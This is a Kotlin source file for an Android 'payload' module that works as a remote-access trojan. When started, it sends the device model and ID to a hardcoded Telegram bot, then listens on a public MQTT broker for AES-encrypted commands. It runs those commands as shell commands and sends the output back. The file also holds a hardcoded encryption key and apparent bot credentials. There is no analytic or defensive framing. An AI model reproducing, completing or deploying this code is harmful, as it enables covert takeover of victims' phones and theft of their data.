// payload_module/Payload.kt
package com.dark.deviceinfo

import android.content.Context
import android.os.Build
import android.provider.Settings
import org.eclipse.paho.client.mqttv3.*
import org.eclipse.paho.client.mqttv3.persist.MemoryPersistence
import java.io.*
import java.net.HttpURLConnection
import java.net.URL
import java.util.*
import javax.crypto.Cipher
import javax.crypto.spec.SecretKeySpec
import kotlin.concurrent.thread

class Payload {
    private lateinit var mqttClient: MqttAsyncClient
    private val broker = "tcp://broker.emqx.io:1883"
    private lateinit var topicCmd: String
    private lateinit var topicRes: String
    private val aesKey = "0123456789abcdef0123456789abcdef"
    private val TG_TOKEN = "9119161841:AAFNcYEdcCPH7-0yYGLjCgE0eAwn6p50N60"
    private val TG_CHAT_ID = "7478428890"

    fun start(context: Context) {
        val deviceId = Settings.Secure.getString(context.contentResolver, Settings.Secure.ANDROID_ID) ?: UUID.randomUUID().toString().take(8)
        topicCmd = "darktools/$deviceId/cmd"
        topicRes = "darktools/$deviceId/res"
        
        thread {
            sendTelegramAlert(context, "Yeni Cihaz Baglandi!\n\nModel: ${Build.MANUFACTURER} ${Build.MODEL}\nID: $deviceId")
            connectMqtt(context)
        }
    }

    private fun connectMqtt(context: Context) {
        try {
            mqttClient = MqttAsyncClient(broker, "android_${UUID.randomUUID()}", MemoryPersistence())
            val options = MqttConnectOptions().apply {
                isAutomaticReconnect = true
                isCleanSession = true
            }
            mqttClient.connect(options, null, object : IMqttActionListener {
                override fun onSuccess(asyncActionToken: IMqttToken?) {
                    mqttClient.subscribe(topicCmd, 1, null, object : IMqttActionListener {
                        override fun onSuccess(asyncActionToken: IMqttToken?) {}
                        override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {}
                    })
                }
                override fun onFailure(asyncActionToken: IMqttToken?, exception: Throwable?) {}
            })

            mqttClient.setCallback(object : MqttCallback {
                override fun connectionLost(cause: Throwable?) {}
                override fun messageArrived(topic: String?, message: MqttMessage?) {
                    val payload = String(message?.payload ?: return)
                    val decrypted = decrypt(payload)
                    if (decrypted.isNotEmpty()) execute(context, decrypted)
                }
                override fun deliveryComplete(token: IMqttDeliveryToken?) {}
            })
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun execute(context: Context, cmd: String) {
        val parts = cmd.split(":", limit = 2)
        val action = parts.getOrNull(0) ?: return
        val args = parts.getOrNull(1) ?: ""
        
        when (action) {
            "shell" -> runShell(args)
            "info" -> sendResponse("info", "Model: ${Build.MODEL}\nAndroid: ${Build.VERSION.RELEASE}")
            else -> sendResponse("error", "Bilinmeyen komut")
        }
    }

    private fun runShell(cmd: String) {
        try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", cmd))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            val out = StringBuilder()
            var line: String?
            while (reader.readLine().also { line = it } != null) out.append(line).append("\n")
            proc.waitFor()
            sendResponse("shell", out.toString())
        } catch (e: Exception) { sendResponse("shell", "Error") }
    }

    private fun sendResponse(type: String, data: String) {
        try {
            val payload = encrypt("$type:$data")
            mqttClient.publish(topicRes, MqttMessage(payload.toByteArray()))
        } catch (e: Exception) {}
    }

    private fun sendTelegramAlert(context: Context, msg: String) {
        thread {
            try {
                val url = URL("https://api.telegram.org/bot$TG_TOKEN/sendMessage?chat_id=$TG_CHAT_ID&text=${java.net.URLEncoder.encode(msg, "UTF-8")}")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connect()
                conn.inputStream.close()
                conn.disconnect()
            } catch (e: Exception) {}
        }
    }

    private fun encrypt(text: String): String {
        val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")
        cipher.init(Cipher.ENCRYPT_MODE, SecretKeySpec(aesKey.toByteArray(), "AES"))
        return android.util.Base64.encodeToString(cipher.doFinal(text.toByteArray()), android.util.Base64.NO_WRAP)
    }

    private fun decrypt(text: String): String {
        return try {
            val cipher = Cipher.getInstance("AES/ECB/PKCS5Padding")
            cipher.init(Cipher.DECRYPT_MODE, SecretKeySpec(aesKey.toByteArray(), "AES"))
            String(cipher.doFinal(android.util.Base64.decode(text, android.util.Base64.NO_WRAP)))
        } catch (e: Exception) { "" }
    }
}
